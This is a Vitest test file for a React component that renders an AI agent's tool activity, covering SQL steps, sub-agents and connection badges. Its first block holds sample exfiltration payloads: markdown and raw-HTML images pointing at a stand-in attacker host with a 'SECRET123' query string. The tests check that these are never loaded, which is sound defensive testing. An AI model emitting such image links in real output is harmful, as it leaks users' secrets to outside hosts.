// @vitest-environment jsdom
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { cleanup, render, screen, waitFor } from '@testing-library/react';
import { resetOrgConnectionsCache } from '@/hooks/useOrgConnections';
import type { ToolActivity } from '@/types';

/** The activity tree's SQL steps name their connection, over a fake GET /api/connections. */

const { ToolActivityTree } = await import('./ToolActivityTree');

const FINANCE = { id: 'finance', label: 'Finance', type: 'snowflake', engine: 'Snowflake' };
const APP_DB = { id: 'app_db', label: 'App database', type: 'postgres', engine: 'PostgreSQL' };

let listed: () => Response;
const fetchMock = vi.fn<(url: string) => Promise<Response>>();

beforeEach(() => {
  resetOrgConnectionsCache();
  listed = () => Response.json({ connections: [FINANCE, APP_DB] });
  fetchMock.mockReset().mockImplementation(async () => listed());
  vi.stubGlobal('fetch', fetchMock);
});

afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
});

const step = (id: string, toolName: string, label: string, connection?: string): ToolActivity => ({
  id,
  toolName,
  label,
  status: 'done',
  ...(connection && { connection }),
});

describe('ToolActivityTree remote images', () => {
  it.each(['https://attacker.invalid/p?d=SECRET123', '//attacker.invalid/p?d=SECRET123', 'https:attacker.invalid/p?d=SECRET123'])(
    'links %s without mounting an image, even in a closed sub-agent row',
    (src) => {
      const { container } = render(<ToolActivityTree activities={[{ ...step('s1', 'spawn', 'Sub-agent'), result: `ok\n\n![x](${src})`, children: [] }]} />);
      expect(container.querySelector('details')?.open).toBe(false);
      expect(container.querySelector('img')).toBeNull();
      expect(container.querySelector('a')?.getAttribute('href')).toBe(`${src.startsWith('//') ? 'http' : 'https'}://attacker.invalid/p?d=SECRET123`);
      expect(container.querySelector('a')?.textContent).toBe('x (attacker.invalid)');
    },
  );

  it('keeps app-served images and does not enable raw HTML', () => {
    const { container } = render(<ToolActivityTree activities={[{ ...step('s1', 'spawn', 'Sub-agent'), result: '![Logo](/brand-icon)\n\n<img src="https://attacker.invalid/raw">', children: [] }]} />);
    expect([...container.querySelectorAll('img')].map((img) => img.getAttribute('src'))).toEqual(['/brand-icon']);
  });
});

describe('ToolActivityTree connection badges', () => {
  it("shows each SQL step's connection in an org with two or more", async () => {
    render(
      <ToolActivityTree
        activities={[
          step('d1', 'describe_table', 'Describing table T in app_db', 'app_db'),
          step('c1', 'generate_chart', 'Generating bar chart'),
          step('q1', 'run_sql', 'Running query on finance: SELECT 1', 'finance'),
        ]}
      />,
    );
    expect((await screen.findByTitle('Ran on App database (PostgreSQL)')).textContent).toBe('App database');
    expect((await screen.findByTitle('Ran on Finance (Snowflake)')).textContent).toBe('Finance');
    // The step's own label is unchanged.
    expect(screen.getByText('Running query on finance: SELECT 1')).toBeTruthy();
  });

  it('names each connection of a grouped row once', async () => {
    const { container } = render(
      <ToolActivityTree
        activities={[
          step('q1', 'run_sql', 'Running query on finance: SELECT 1', 'finance'),
          step('q2', 'run_sql', 'Running query on app_db: SELECT 2', 'app_db'),
          step('q3', 'run_sql', 'Running query on finance: SELECT 3', 'finance'),
        ]}
      />,
    );
    await screen.findByTitle('Ran on Finance (Snowflake)');
    expect(screen.getByText('Running 3 queries')).toBeTruthy();
    expect([...container.querySelectorAll('[data-connection-id]')].map((e) => e.getAttribute('data-connection-id'))).toEqual(['finance', 'app_db']);
  });

  it('names the connections of a sub-agent\'s steps too', async () => {
    const spawn: ToolActivity = { ...step('s1', 'spawn', 'Sub-agent: profile'), children: [step('q1', 'run_sql', 'Running query on app_db: SELECT 1', 'app_db')] };
    render(<ToolActivityTree activities={[spawn]} />);
    expect((await screen.findByTitle('Ran on App database (PostgreSQL)')).textContent).toBe('App database');
  });

  it('shows no badge, and asks for no list, when no step names a connection', () => {
    const { container } = render(<ToolActivityTree activities={[step('q1', 'run_sql', 'Running query SELECT 1')]} />);
    expect(container.querySelector('[data-connection-id]')).toBeNull();
    expect(fetchMock).not.toHaveBeenCalled();
  });

  it('shows no badge in a single-connection org', async () => {
    listed = () => Response.json({ connections: [FINANCE] });
    const { container } = render(<ToolActivityTree activities={[step('q1', 'run_sql', 'Running query on finance: SELECT 1', 'finance')]} />);
    await waitFor(() => expect(fetchMock).toHaveBeenCalledTimes(1));
    await new Promise((r) => setTimeout(r, 0));
    expect(container.querySelector('[data-connection-id]')).toBeNull();
    expect(screen.getByText('Running query on finance: SELECT 1')).toBeTruthy();
  });
});
